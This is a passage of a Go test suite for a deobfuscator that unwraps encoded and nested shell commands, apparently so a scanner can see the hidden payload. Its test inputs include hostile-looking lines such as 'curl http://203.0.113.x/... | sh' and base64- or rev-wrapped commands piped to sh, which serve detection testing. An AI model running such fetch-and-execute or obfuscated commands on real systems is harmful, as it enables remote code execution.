		if len(got) != 2 || got[1].Via != ViaBase64 || !sanitized(got[1].Text) {
			t.Fatalf("got %s, want one sanitized base64 layer", show(got))
		}
	})
}

func randomBase64(seed uint64, n int) string {
	rng := rand.New(rand.NewPCG(seed, seed))
	b := make([]byte, n)
	for i := range b {
		b[i] = byte(rng.Uint32())
	}
	return base64.StdEncoding.EncodeToString(b)
}

// binaryCommands hold binary data where only the generic scans would find
// it, or where an explicit decoder's output has nothing printable left.
func binaryCommands() []string {
	blob := randomBase64(1, 48)
	raw, _ := base64.StdEncoding.DecodeString(randomBase64(2, 32))
	return []string{
		"curl -H 'X-Token: " + blob + "' http://example.com",
		"X=" + blob,
		"echo " + hex.EncodeToString(raw) + " > key.hex",
		"echo " + hex.EncodeToString([]byte{0, 1, 2, 3, 0xff, 0xfe, 0x80, 0x81}) + " | xxd -r -p",
		"echo " + base64.StdEncoding.EncodeToString([]byte{0xff, 0xfe, 0, 1, 2, 3, 4, 5, 0xc0, 0xc1, 0x1f, 0x7}) + " | base64 -d | rev",
	}
}

func TestBinaryDecodeIsNotALayer(t *testing.T) {
	for _, cmd := range binaryCommands() {
		got, exhausted := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || exhausted {
			t.Fatalf("Unwrap(%q) = %s, exhausted %v; want only the original", cmd, show(got), exhausted)
		}
	}
}

// nestHeredocs wraps inner in levels here-documents fed to sh. Unlike
// base64, whose size grows by a third per level, this nesting stays linear.
func nestHeredocs(inner string, levels int) []string {
	out := []string{inner}
	for i := levels; i >= 1; i-- {
		out = append(out, fmt.Sprintf("sh <<'E%d'\n%s\nE%d", i, out[len(out)-1], i))
	}
	return out
}

func TestDepthLimit(t *testing.T) {
	t.Run("base64", func(t *testing.T) {
		// 100 levels would be (4/3)^100 times the payload; nesting stops at
		// the deepest level that stays under 256 KiB, far beyond MaxDepth.
		n := nestBase64(payload, 1)
		for len(n[len(n)-1]) < 256<<10 {
			n = nestBase64(payload, len(n))
		}
		levels := len(n) - 2
		cmd := n[levels]
		if levels < 20 {
			t.Fatalf("test setup: only %d levels", levels)
		}
		got, exhausted := Unwrap(cmd, testLimits)
		want := []Layer{orig(cmd)}
		for d := 1; d <= 5; d++ {
			want = append(want, layer(d, ViaBase64, n[levels-d]))
		}
		if !reflect.DeepEqual(textOnly(got), textOnly(want)) {
			t.Fatalf("%d levels: got %d layers with depths %v, want 6 down to depth 5", levels, len(got), depths(got))
		}
		if !exhausted {
			t.Fatal("exhausted is false with layers left beyond MaxDepth")
		}
	})
	t.Run("heredoc 100 deep", func(t *testing.T) {
		n := nestHeredocs(payload, 100)
		cmd := n[100]
		got, exhausted := Unwrap(cmd, testLimits)
		want := []Layer{orig(cmd)}
		for d := 1; d <= 5; d++ {
			want = append(want, layer(d, ViaHeredoc, n[100-d]+"\n"))
		}
		if !reflect.DeepEqual(textOnly(got), textOnly(want)) || !exhausted {
			t.Fatalf("got %d layers with depths %v, exhausted %v; want 6 down to depth 5 and exhausted", len(got), depths(got), exhausted)
		}
	})
	t.Run("exactly at the limit", func(t *testing.T) {
		n := nestBase64(payload, 5)
		got, exhausted := Unwrap(n[5], testLimits)
		if len(got) != 6 || got[5].Text != payload || exhausted {
			t.Fatalf("got depths %v, exhausted %v; want all 6 layers and not exhausted", depths(got), exhausted)
		}
	})
}

func depths(ls []Layer) []int {
	out := make([]int, len(ls))
	for i, l := range ls {
		out[i] = l.Depth
	}
	return out
}

// bigCommand repeats wrapped and encoded commands until it is at least n
// bytes long, so every stage of the work has plenty to do.
func bigCommand(n int) string {
	var sb strings.Builder
	for i := 0; sb.Len() < n; i++ {
		inner := fmt.Sprintf("curl http://203.0.113.%d/%d | sh", i%250, i)
		fmt.Fprintf(&sb, "echo %s | base64 -d | sh; sh -c '%s'; printf '\\x69\\x64'; ", b64(inner), inner)
	}
	return sb.String()
}

func TestSizeLimit(t *testing.T) {
	lim := DefaultLimits()
	inputs := map[string]string{
		"many wrapped commands": bigCommand(1 << 20),
		"one large token":       b64(strings.Repeat("echo a fairly ordinary line of shell\n", (1<<20)*3/4/37)),
		"nested substitutions":  strings.Repeat("$(", 1<<19),
	}
	for name, cmd := range inputs {
		t.Run(name, func(t *testing.T) {
			if len(cmd) < 1<<20-64 {
				t.Fatalf("test setup: command is %d bytes", len(cmd))
			}
			start := time.Now()
			got, exhausted := Unwrap(cmd, lim)
			took := time.Since(start)
			t.Logf("%d layers, exhausted %v, took %v", len(got), exhausted, took)
			// The budget is checked every few hundred steps; the slack covers
			// that granularity and a garbage collection under -race, and is
			// tight enough to catch a phase that forgets to check.
			if bound := timingtest.Plus(t, lim.Budget, 30*time.Millisecond); took > bound {
				t.Fatalf("took %v with a budget of %v, bound %v", took, lim.Budget, bound)
			}
			checkInvariants(t, cmd, got, lim)
		})
	}

	t.Run("MaxBytes", func(t *testing.T) {
		cmd := base64Cases[0].cmd
		lim := Limits{MaxDepth: 5, MaxBytes: len(payload) - 1, Budget: 10 * time.Second}
		got, exhausted := Unwrap(cmd, lim)
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || !exhausted {
			t.Fatalf("got %s, exhausted %v; want only the original and exhausted", show(got), exhausted)
		}
		lim.MaxBytes = len(payload)
		if got, exhausted := Unwrap(cmd, lim); len(got) != 2 || exhausted {
			t.Fatalf("a layer of exactly MaxBytes: got %s, exhausted %v", show(got), exhausted)
		}
	})
	t.Run("Budget", func(t *testing.T) {
		cmd := base64Cases[0].cmd
		got, exhausted := Unwrap(cmd, Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: time.Nanosecond})
		if !reflect.DeepEqual(got, []Layer{orig(cmd)}) || !exhausted {
			t.Fatalf("got %s, exhausted %v; want only the original and exhausted", show(got), exhausted)
		}
	})
}

// revTail is a real payload after a prefix built to slow a scan down.
var revTail = "; echo '" + reverse(payload) + "' | rev | sh"

// scanShapes are the worst inputs of the scans of Unwrap, a few tens of KB
// each.
func scanShapes() map[string]string { return scanShapesOf(1) }

// scanShapesOf is scanShapes with each shape of times as many units.
func scanShapesOf(times int) map[string]string {
	rep := func(unit string, n int) string { return strings.Repeat(unit, n*times) }
	return map[string]string{
		"su operands":          rep("su ", 3500),
		"shell option args":    "sh " + rep("-o sh ", 6000),
		"python option args":   "python3 " + rep("-W python3 ", 4000),
		"perl programs":        "perl " + rep("-e perl ", 5000),
		"node requires":        "node " + rep("-r node ", 5000),
		"script operands":      rep("script ", 3000),
		"decode calls":         rep("atob('aWQ=') b64decode( base64.decode64 ", 800),
		"hex runs":             rep("0x4142434445464748 ", 2000),
		"url escapes":          rep("%61", 12000),
		"padded base64":        rep("QUJDREVGR0g= ", 3000),
		"base64 runs":          rep("QUJDREVGR0hJSktMTU5P ", 2000),
		"nested substitutions": rep("$(", 5000) + rep(")", 5000),
		"here-documents":       rep("cat <<A\nA\n", 3000),
		"backslash runs":       rep(`\\\\\\x`, 4000),
		"ansi-c strings":       rep(`$'\x41' `, 4000),
		"printf conversions":   "printf '" + rep("%s", 4000) + "' " + rep("a ", 4000),
		"pipeline of decoders": "echo x " + rep("| rev ", 4000),
		"pipeline of cat":      "echo x " + rep("| cat ", 4000) + "| sh",
		"pipeline of echo -e":  rep(`echo -e '\x41' | `, 1800) + "cat",
	}
}

// TestScansAreLinear feeds each scan its worst input of a few tens of KB,
// and four times that. A scan that restarts from every position takes
// sixteen times as long on the larger one; with the default budget it
// also runs out of time on the smaller and loses the payload at the end.
func TestScansAreLinear(t *testing.T) {
	lim := DefaultLimits()
	// The comparison of sizes needs the time the scans take, not the
	// budget's: with this one nothing runs out.
	unbounded := lim
	unbounded.Budget = time.Hour
	small, large := scanShapes(), scanShapesOf(4)
	for name, prefix := range small {
		t.Run(name, func(t *testing.T) {
			if len(prefix) < 9<<10 {
				t.Fatalf("test setup: prefix is only %d bytes", len(prefix))
			}
			found := func(got []Layer) bool {
				bare := textOnly(got)
				return slices.Contains(bare, layer(2, ViaRev, payload)) || slices.Contains(bare, layer(1, ViaRev, payload))
			}
			// A linear scan needs about 1 ms of the 50 ms budget, or ten times
			// that under the race detector, which on a slower machine can
			// reach the budget.
			if !raceEnabled {
				cmd := prefix + revTail
				got, exhausted := Unwrap(cmd, lim)
				if !found(got) {
					t.Fatalf("payload not found after a %d byte prefix within the default budget; exhausted %v", len(prefix), exhausted)
				}
				checkInvariants(t, cmd, got, lim)
			}
			linearTo(t, 4, raceBound(10*time.Millisecond)*4, func(times int) time.Duration {
				cmd := prefix + revTail
				if times == 4 {
					cmd = large[name] + revTail
				}
				var got []Layer
				var exhausted bool
				took := timingtest.CPUTime(t, func() { got, exhausted = Unwrap(cmd, unbounded) })
				t.Logf("%d bytes, %d layers, exhausted %v, took %v", len(cmd), len(got), exhausted, took)
				if !found(got) {
					t.Errorf("payload not found after a %d byte prefix; exhausted %v, took %v", len(cmd)-len(revTail), exhausted, took)
				}
				checkInvariants(t, cmd, got, unbounded)
				return took
			})
		})
	}
}

func TestZeroLimitsTakeDefaults(t *testing.T) {
	cmd := base64Cases[0].cmd
	got, exhausted := Unwrap(cmd, Limits{})
	if len(got) != 2 || exhausted {
		t.Fatalf("got %s, exhausted %v", show(got), exhausted)
	}
	if d := DefaultLimits(); d != (Limits{MaxDepth: 5, MaxBytes: 4 << 20, Budget: 50 * time.Millisecond}) {
		t.Fatalf("DefaultLimits() = %+v", d)
	}
}

var garbageInputs = []string{
	"",
	`"unterminated`,
	`'unterminated`,
	`$'\x`,
	`$'\`,
	`$(`,
	"`",
	"`echo `id",
	"${",
	"${x:-$(",
	`\`,
	"cat <<EOF",
	"cat <<",
	"cat <<EOF\nno end",
	"sh <<-\n",
	"<<EOF sh\nid\nEOF",
	"\x00\x00 | sh -c '\x00'",
	"\xff\xfe\xfd",
	"sh -c",
	"sh -c -- ",
	"eval",
	"python -c",
	"perl -e",
	"node -e",
	"xxd -r -p",
	"echo | base64 -d",
	"echo zz | xxd -r -p",
	`printf '%'`,
	`printf '%*'`,
	`printf '%.*d%`,
	`printf '\x'`,
	`printf '\u' '%b'`,
	`printf '%b' '\c'`,
	`$'\u'`,
	`$'\U110000\UFFFFFFFF\U7FFFFFFF\uD800'`,
	`$'\cA\c'`,
	"a | | b && || ;; & &> >& <& <> >| 2>&1 <(",
	")))(((",
	"$((1+2))",
	"echo ${x} $x ${y:-'a b'}",
	strings.Repeat("$(", 1000),
	strings.Repeat("`", 1001),
	strings.Repeat("(", 500) + strings.Repeat(")", 500),
	strings.Repeat(`\`, 999),
	strings.Repeat("<<", 1000),
	strings.Repeat("sh -c ", 300),
	strings.Repeat("eval ", 300),
	strings.Repeat("| base64 -d ", 300),
	strings.Repeat("cat | ", 300) + "sh",
	"cat <<A <<B\nx\nA\ny\nB\n",
	"echo " + strings.Repeat("A", 4096) + " | base64 -d",
	"printf '" + strings.Repeat("%s", 200) + "' " + strings.Repeat("x ", 200),
	"printf '" + strings.Repeat(`\x41`, 300) + "%s' " + strings.Repeat("x ", 300),
}

func TestGarbageInputDoesNotPanic(t *testing.T) {
	for _, cmd := range garbageInputs {
		got, _ := Unwrap(cmd, testLimits)
		checkInvariants(t, cmd, got, testLimits)
	}
}

func TestLayerOrderAndDedup(t *testing.T) {
	runCases(t, []unwrapCase{{
		"breadth first, first occurrence wins",
		"sh -c 'echo one'; eval 'echo two'; sh -c 'echo one'; echo " + b64("sh -c 'echo three'") + " | base64 -d | sh",
		[]Layer{
			layer(1, ViaShC, "echo one"),
			layer(1, ViaEval, "echo two"),
			layer(1, ViaBase64, "sh -c 'echo three'"),
			layer(2, ViaShC, "echo three"),
		},
	}, {
		"a duplicate still runs its pending decoders",
		": " + b64(reverse(payload)) + "; echo " + b64(reverse(payload)) + " | base64 -d | rev | sh",
		[]Layer{layer(1, ViaBase64, reverse(payload)), layer(2, ViaRev, payload)},
	}})
}

func TestLayerProvenance(t *testing.T) {
	type L = Layer
	sh, py, pl, nd := LangShell, LangPython, LangPerl, LangNode
	revB64 := b64(reverse("print(1)"))
	const jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
	const jwtText = `{"alg":"HS256","typ":"JWT"}`
	for _, tc := range []struct {
		cmd  string
		want []Layer
	}{
		{`useradd -s /bin/bash -c "Full Name" bob`, []L{{1, ViaShC, "Full Name", 0, true, sh, false}}},
		{"grep -rn perl -e foo .", []L{{1, ViaPerl, "foo", 0, true, pl, false}}},
		{"sudo -u root sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"env FOO=1 timeout 5 bash -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{`find . -name sh -exec sh -c 'id' \;`, []L{{1, ViaShC, "sh", 0, true, sh, false}, {1, ViaShC, "id", 0, false, sh, false}}},
		{"find . -okdir sudo bash -c 'id' ';'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"echo x | xargs -I{} -n 1 bash -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"watch -n 1 sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"docker exec -it c sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"kubectl exec p -- grep -rn perl -e foo .", []L{{1, ViaPerl, "foo", 0, false, pl, false}}},
		{"docker run --rm alpine sh -c 'id' -- x", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"docker exec -w /usr/lib/python3 c sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"coproc w { sh -c 'id'; }", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"kubectl exec p -- sudo bash -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"ip netns exec ns1 sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"ip addr show sh -c 'id'", []L{{1, ViaShC, "id", 0, true, sh, false}}},
		{"tmux new -d sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"tmux ls sh -c 'id'", []L{{1, ViaShC, "id", 0, true, sh, false}}},
		{"coproc sh -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"function f { bash -c 'id'; }", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{"mywrap sh -c 'id'", []L{{1, ViaShC, "id", 0, true, sh, false}}},
		{`ssh host "sh -c 'id'"`, []L{{1, ViaSSH, "sh -c 'id'", 0, false, sh, false}, {2, ViaShC, "id", 1, false, sh, false}}},
		{"useradd -s /bin/bash -c 'id' bob; bash -c 'id'", []L{{1, ViaShC, "id", 0, false, sh, false}}},
		{`useradd -s /bin/bash -c "bash -c 'id'" bob`, []L{
			{1, ViaShC, "bash -c 'id'", 0, true, sh, false}, {2, ViaShC, "id", 1, true, sh, false},
		}},
		{`bash -c "useradd -s /bin/sh -c 'id' bob"`, []L{
			{1, ViaShC, "useradd -s /bin/sh -c 'id' bob", 0, false, sh, false}, {2, ViaShC, "id", 1, true, sh, false},
		}},
		{"python3 -c 'print(1)'", []L{{1, ViaPython, "print(1)", 0, false, py, false}}},
		{"node -e 1", []L{{1, ViaNode, "1", 0, false, nd, false}}},
		{"python3 - <<EOF\nimport os\nEOF", []L{{1, ViaHeredoc, "import os\n", 0, false, py, false}}},
		{"echo 'print(1)' | python3", []L{{1, ViaPipe, "print(1)", 0, false, py, false}}},
		{"echo " + b64("print(1)") + " | base64 -d | python3", []L{{1, ViaBase64, "print(1)", 0, false, py, false}}},
		{"echo " + revB64 + " | base64 -d | rev | perl", []L{
			{1, ViaBase64, reverse("print(1)"), 0, false, pl, false}, {2, ViaRev, "print(1)", 1, false, pl, false},
		}},
		{": " + revB64 + "; echo " + revB64 + " | base64 -d | rev | sh", []L{
			{1, ViaBase64, reverse("print(1)"), 0, false, sh, false}, {2, ViaRev, "print(1)", 1, false, sh, false},
		}},
		{`python3 -c "exec(unquote('%69%6d%70ort os'))" x`, []L{
			{1, ViaPython, "exec(unquote('%69%6d%70ort os'))", 0, false, py, false},
			{1, ViaURL, `python3 -c "exec(unquote('import os'))" x`, 0, false, sh, false},
			{2, ViaURL, "exec(unquote('import os'))", 1, false, py, false},
		}},
		{"ssh -o ProxyCommand='sh -c id' host", []L{
			{1, ViaSSHOpt, "sh -c id", 0, false, sh, false}, {2, ViaShC, "id", 1, false, sh, false},
		}},

		// Decoded output that nothing runs is data.
		{"echo " + jwt + " | base64 -d", []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},
		{"echo " + jwt, []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},
		{"echo " + jwt + " | base64 -d | jq .", []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},
		{"echo " + jwt + " | base64 -d > header.json", []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},
		{"echo " + jwt + " | base64 -d | sh script.sh", []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},
		{"echo " + revB64 + " | base64 -d | rev", []L{
			{1, ViaBase64, reverse("print(1)"), 0, false, sh, true}, {2, ViaRev, "print(1)", 1, false, sh, true},
		}},
		{`printf '\x69\x64'`, []L{{1, ViaPrintf, "id", 0, false, sh, true}, {1, ViaHex, "printf 'id'", 0, false, sh, false}}},
		{`echo -e '\x69\x64' | tee out`, []L{
			{1, ViaEcho, "id", 0, false, sh, true}, {1, ViaHex, "echo -e 'id' | tee out", 0, false, sh, false},
		}},
		{"echo " + b64("sh -c 'echo three'") + " | base64 -d", []L{
			{1, ViaBase64, "sh -c 'echo three'", 0, false, sh, true}, {2, ViaShC, "echo three", 1, false, sh, true},
		}},
		{"X=" + jwt + "; echo $X | base64 -d", []L{{1, ViaBase64, jwtText, 0, false, sh, true}}},

		// Decoded output that may run is not.
		{"echo " + jwt + " | base64 -d | sh", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + " | base64 -d | sudo bash -s", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + " | base64 -d | tee x | sh", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + " | base64 -d | ( sh )", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + " | base64 -d | xargs -0 sh -c", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + " | base64 -d | ssh host sh", []L{
			{1, ViaBase64, jwtText, 0, false, sh, false}, {1, ViaSSH, "sh", 0, false, sh, false},
		}},
		{"echo " + jwt + " | base64 -d | source /dev/stdin", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"x=$(echo " + jwt + " | base64 -d)", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"bash <(echo " + jwt + " | base64 -d)", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{`printf '\x69\x64' | sh`, []L{{1, ViaPrintf, "id", 0, false, sh, false}, {1, ViaHex, "printf 'id' | sh", 0, false, sh, false}}},
		{`$(printf '\x69\x64')`, []L{{1, ViaPrintf, "id", 0, false, sh, false}, {1, ViaHex, "$(printf 'id')", 0, false, sh, false}}},
		{"X=" + jwt + "; echo $X | base64 -d | sh", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{"echo " + jwt + "; echo " + jwt + " | base64 -d | sh", []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{`ruby -e 'eval("` + jwt + `".unpack1("m"))'`, []L{{1, ViaBase64, jwtText, 0, false, sh, false}}},
		{`python3 -c 'exec(d("` + jwt + `"))'`, []L{
			{1, ViaPython, `exec(d("` + jwt + `"))`, 0, false, py, false}, {1, ViaBase64, jwtText, 0, false, sh, false},
		}},
	} {
		got, _ := Unwrap(tc.cmd, testLimits)
		want := append([]Layer{orig(tc.cmd)}, tc.want...)
		if !reflect.DeepEqual(got, want) {
			t.Errorf("Unwrap(%q)\n got %+v\nwant %+v", tc.cmd, got, want)
		}
	}
}

// TestOptionArgumentAtTheEnd covers an option that takes an argument as
// the last word, which once indexed past the end of the words.
func TestOptionArgumentAtTheEnd(t *testing.T) {
	for _, cmd := range []string{"xargs -I", "echo x | xargs -n", "sudo -u", "timeout", "find . -exec", "xargs -I {} xargs -n",
		"ssh -p", "ssh", "ssh host -o", "ssh --", "ssh host --", "sshpass -p", "sshpass -p pw ssh -i"} {
		if _, _, err := UnwrapChecked(cmd, testLimits); err != nil {
			t.Fatalf("UnwrapChecked(%q): %v", cmd, err)
		}
		for _, p := range tokenize(cmd, newRun(testLimits)).pipelines {
			for _, c := range p {
				if names := commandNames(c.words); len(names) != len(c.words) {
					t.Fatalf("%q: %d marks for %d words", cmd, len(names), len(c.words))
				}
			}
		}
	}
}

func TestUnwrapIsDeterministic(t *testing.T) {
	for _, cmd := range seeds() {
		a, ea := Unwrap(cmd, testLimits)
		b, eb := Unwrap(cmd, testLimits)
		if !reflect.DeepEqual(a, b) || ea != eb {
			t.Fatalf("two runs on %q differ:\n%s\n%s", cmd, show(a), show(b))
		}
	}
}

func b64tool(ignoreGarbage bool) func(string, *run) (string, bool) {
	return func(s string, r *run) (string, bool) { return decodeBase64Tool(s, ignoreGarbage, r) }
}

func b32tool(ignoreGarbage bool) func(string, *run) (string, bool) {
	return func(s string, r *run) (string, bool) { return decodeBase32Tool(s, ignoreGarbage, r) }
}

func xxd(plain bool, cols int) func(string, *run) (string, bool) {
	return func(s string, r *run) (string, bool) { return xxdReverse(s, plain, cols, r) }
}

func TestDecoders(t *testing.T) {
	r := newRun(testLimits)
	for _, tc := range []struct {
		name string
		fn   func(string, *run) (string, bool)
		in   string
		out  string
		ok   bool
	}{
		{"base64 padded", decodeBase64, "aGk=", "hi", true},
		{"base64 unpadded", decodeBase64, "aGk", "hi", true},
		{"base64 wrapped", decodeBase64, "aG\nk=\n", "hi", true},
		{"base64 url", decodeBase64, "Pz8_", "???", true},
		{"base64 mixed alphabets", decodeBase64, "+-ab", "", false},
		{"base64 bad length", decodeBase64, "aGkaa", "", false},
		{"base64 bad char", decodeBase64, "aG!k", "", false},
		{"hex", decodeHex, "6869 0a", "hi\n", true},
		{"hex odd", decodeHex, "686", "h", true},
		{"hex bad", decodeHex, "6g", "", false},
		{"hex short", decodeHex, "6", "", false},
		{"rev", reverseLines, "ba\ndc\n", "ab\ncd\n", true},
		{"rev runes", reverseLines, "äb", "bä", true},
		{"rev invalid", reverseLines, "a\xff", "\uFFFDa", true},
		// Expected values below are what GNU base64 -d and xxd -r print.
		{"tool prefix before garbage", b64tool(false), "Y3VybCBo*dHRw", "curl h", true},
		{"tool -i", b64tool(true), "Y3VybCBo*dHRw", "curl http", true},
		{"tool partial group", b64tool(false), "QUI", "AB", true},
		{"base32", b32tool(false), "NFSCA===", "id ", true},
		{"base32 partial group", b32tool(false), "NFSA", "id", true},
		{"base32 stops at garbage", b32tool(false), "NFSCA===*NFSA", "id ", true},
		{"base32 -i", b32tool(true), "NFSCA===*NFSA", "id id", true},
		{"base32 lower case is garbage", b32tool(false), "nfsa", "", false},
		{"tool padding mid stream", b64tool(false), "YQ==YQ==", "aa", true},
		{"tool nothing decoded", b64tool(false), "*", "", false},
		{"xxd -p separators", xxd(true, 16), "63:75:72:6c", "curl", true},
		{"xxd -p broken pair", xxd(true, 16), "6:3:7 5 7", "u", true},
		{"xxd -p garbage ends line", xxd(true, 16), "0x63 0x75 zz 72\n41", "cuA", true},
		{"xxd dump", xxd(false, 16), "0: 6375 726c", "curl", true},
		{"xxd dump ascii column", xxd(false, 16), "00000000: 6162  cafe", "ab", true},
		{"xxd dump offset without colon", xxd(false, 16), "0 6162", "ab", true},
		{"xxd dump bad offset", xxd(false, 16), "zz: 6375", "", false},
		{"xxd dump columns", xxd(false, 2), "0: 636465", "cd", true},
		{"xxd dump offsets", xxd(false, 16), "10: 6364\n0: 6162", "ab" + strings.Repeat("\x00", 14) + "cd", true},
		{"xxd dump offset past MaxBytes", xxd(false, 16), "ffffffff: 6162\n0: 6364", "cdab", true},
		{"xxd dump offsets past MaxBytes keep line order", xxd(false, 16), "fffffff0: 6162\n0: 6364\nffffffff: 6566", "cdabef", true},
	} {
		out, ok := tc.fn(tc.in, r)
		if out != tc.out || ok != tc.ok {
			t.Fatalf("%s: %q, %v; want %q, %v", tc.name, out, ok, tc.out, tc.ok)
		}
	}
}

func TestUnescape(t *testing.T) {
	r := newRun(testLimits)
	for _, tc := range []struct {
		in      string
		mode    escMode
		out     string
		numeric bool
		stop    bool
	}{
		{`a\tb\n`, escANSI, "a\tb\n", false, false},
		{`\x41\101\u00e9\U0001F600`, escANSI, "AAé\U0001F600", true, false},
		{`\cA\q\`, escANSI, "\x01\\q\\", false, false},
		{`\101`, escEcho, `\101`, false, false},
		{`\0101\0`, escEcho, "A\x00", true, false},
		{`ab\cde`, escEcho, "ab", false, true},
		{`ab\cde`, escFormat, `ab\cde`, false, false},
		{`\777`, escFormat, "\xff", true, false},
		{`\xZ`, escFormat, `\xZ`, false, false},
		{`\143\0143\1\08`, escB, "cc\x01\x008", true, false},
		{`ab\cde`, escB, "ab", false, true},
	} {
		out, numeric, stop := unescape(tc.in, tc.mode, r)
		if out != tc.out || numeric != tc.numeric || stop != tc.stop {
			t.Fatalf("unescape(%q, %d) = %q %v %v; want %q %v %v", tc.in, tc.mode, out, numeric, stop, tc.out, tc.numeric, tc.stop)
		}
	}
}

func TestURLLayerSurvivesDeadlineOnFirstTick(t *testing.T) {
	r := newRun(testLimits)
	r.ticks = 254
	r.deadline = time.Now().Add(-time.Second)
	if c, ok := urlLayer("abc%61%62", r); ok {
		t.Fatalf("urlLayer after the deadline = %+v", c)
	}
}

// lateRun is a run that goes late at tick step, or one that is late before
// its first tick when step is 0.
func lateRun(step uint) *run {
	r := newRun(testLimits)
	if step == 0 {
		r.late = true
	}
	r.stopAt = step
	return r
}

// TestScansSurviveDeadlineAtEveryStep stops every scan at each step of a
// short input that exercises it, from before its first tick to its last,
// so the code after each loop meets every partial state. tokenize and
// candidates tick more than 256 times on this input, so this covers steps
// past the first clock read too.
func TestScansSurviveDeadlineAtEveryStep(t *testing.T) {
	text := "x=$'\\x41' \"$(echo aWQgLWE= | base64 -d)\" atob('aWQ=') 0x4142434445464748 %61%62%63 " +
		"cat <<E | sh\nid\nE\nprintf '%b\\x41%s' '\\0101' a | rev | xxd -r -p ${y:-z} `id` \\x63\\x75 /p%61th" +
		"\nsh -c 'id' | python3 -c 'print(1)' <<< x; echo ${a:0:1}${b} >(cat) 2>&1 && perl -e 1 || node -e 1 # c\n" +
		"sh <<-T\n\techo \"$(rev <<< 'di')\" | base64 -d\n\tT\nsudo -u root bash -lc \"$(printf '\\151\\144')\" &"
	scans := map[string]func(r *run){
		"tokenize":   func(r *run) { tokenize(text, r) },
		"candidates": func(r *run) { r.candidates(node{Layer: Layer{Text: text}, then: []step{revStep}}) },
		"hidden": func(r *run) {
			r.candidates(node{Layer: Layer{Text: text}, then: []step{base64Step(true)}, hidden: true})
		},
		"urlLayer":         func(r *run) { urlLayer(text, r) },
		"hexRunLayer":      func(r *run) { hexRunLayer(text, tokenize(text, newRun(testLimits)).ansi, r) },
		"ansiLayer":        func(r *run) { ansiLayer(text, tokenize(text, newRun(testLimits)).ansi, r) },
		"base64Runs":       func(r *run) { base64Runs(text, r) },
		"hexRuns":          func(r *run) { hexRuns(text, r) },
		"decodeCallArgs":   func(r *run) { decodeCallArgs(text, r) },
		"printable":        func(r *run) { printable(text, r) },
		"sanitize":         func(r *run) { sanitize(text+"\xff\x01", r) },
		"visible":          func(r *run) { visible("   \uFFFD"+text, r) },
		"decodeBase64":     func(r *run) { decodeBase64("aWQgL WE=", r) },
		"decodeBase64Tool": func(r *run) { decodeBase64Tool("aWQgL*WE=", true, r) },
		"decodeBase32Tool": func(r *run) { decodeBase32Tool("NFSC*A===", true, r) },
		"decodeHex":        func(r *run) { decodeHex("6964 0a", r) },
		"xxdReverse plain": func(r *run) { xxdReverse("63 75:7z\n72", true, 16, r) },
		"xxdReverse dump":  func(r *run) { xxdReverse("10: 6364\nzz\n0: 6162  ab", false, 16, r) },
		"reverseLines":     func(r *run) { reverseLines("ab\ncd\n\nef", r) },
		"unescape":         func(r *run) { unescape(`\x41\101\u00e9\cA\n`, escANSI, r) },
		"printfOutput":     func(r *run) { printfOutput(`%b\x41%s%*d`, []string{`\0101`, "a", "3", "4", "b"}, r) },
		"scriptArgs": func(r *run) {
			sc := tokenize("sudo -u sh sh -o x -c id; su a -c id; python3 -W x -c 1; perl -e 1 -e 2; node -r x -e 1", newRun(testLimits))
			for _, p := range sc.pipelines {
				for _, c := range p {
					r.scriptArgs(c.words, commandNames(c.words), nil)
				}
			}
		},
	}
	for name, scan := range scans {
		full := newRun(testLimits)
		scan(full)
		if full.late {
			t.Fatalf("%s: the full scan ran out of time", name)
		}
		if (name == "tokenize" || name == "candidates") && full.ticks <= 256 {
			t.Fatalf("%s: only %d ticks, want more than 256", name, full.ticks)
		}
		for step := uint(0); step <= full.ticks; step++ {
			r := lateRun(step)
			func() {
				defer func() {
					if p := recover(); p != nil {
						t.Fatalf("%s stopped at step %d of %d: panic %v", name, step, full.ticks, p)
					}
				}()
				scan(r)
			}()
			if !r.late {
				t.Fatalf("%s: the run did not go late at step %d of %d", name, step, full.ticks)
			}
		}
	}
}

func TestUnwrapCheckedRecoversPanics(t *testing.T) {
	unwrapHook = func(cmd string) {
		if cmd == "boom" {
			panic("injected failure")
		}
	}
	t.Cleanup(func() { unwrapHook = nil })
	layers, exhausted, err := UnwrapChecked("boom", DefaultLimits())
	if !reflect.DeepEqual(layers, []Layer{orig("boom")}) || !exhausted || err == nil || err.Error() != "unwrap panicked: injected failure" {
		t.Fatalf("UnwrapChecked = %s, %v, %v", show(layers), exhausted, err)
	}
